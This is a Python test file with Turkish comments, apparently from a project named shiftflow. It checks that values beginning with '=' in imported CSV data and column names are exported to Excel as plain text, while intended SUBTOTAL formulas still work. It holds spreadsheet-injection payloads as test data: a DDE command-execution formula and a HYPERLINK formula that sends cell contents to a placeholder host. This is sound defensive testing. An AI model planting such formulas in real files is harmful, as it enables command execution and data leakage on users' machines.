"""Ön test (18 Aralık 2026) bulguları: dosyadan gelen veri çıktı Excel'inde formüle dönüşmez."""

import pandas as pd
from openpyxl import load_workbook

from shiftflow.engine import io
from shiftflow.engine.session import Session

ENJEKSIYON = ["=cmd|' /C calc'!A0", '=HYPERLINK("http://x.test/?"&A1,"tikla")']


def _formuller(path):
    wb = load_workbook(path)
    return [(ws.title, c.coordinate, c.value) for ws in wb for r in ws.iter_rows() for c in r if c.data_type == "f"]


def test_csv_hucresindeki_formul_ciktida_metin_kalir(tmp_path):
    src = tmp_path / "enj.csv"
    src.write_text("Ad;Adet\n=cmd|' /C calc'!A0;5\n\"=HYPERLINK(\"\"http://x.test/?\"\"&A1,\"\"tikla\"\")\";3\n",
                   encoding="utf-8")
    s = Session()
    s.add_source("V", io.read_source(str(src)))
    out = tmp_path / "o.xlsx"
    s.export(str(out))
    assert _formuller(out) == []
    ws = load_workbook(out)["V"]
    assert [ws["A2"].value, ws["A3"].value] == ENJEKSIYON  # içerik korunur, yalnız metin olarak


def test_sutun_adindaki_formul_metin_kalir_toplam_formulu_calisir(tmp_path):
    s = Session()
    s.add_source("V", pd.DataFrame({"=1+1": ["a", "b"], "Adet": [1, 2]}))
    out = tmp_path / "o.xlsx"
    s.export(str(out), [("V", "S", {"totals": True})])
    ws = load_workbook(out)["S"]
    assert ws["A1"].value == "=1+1" and ws["A1"].data_type == "s"
    # bilerek yazılan toplam formülü çalışmaya devam eder
    formuller = [v for _, _, v in _formuller(out)]
    assert formuller and all(v.startswith("=SUBTOTAL(") for v in formuller)
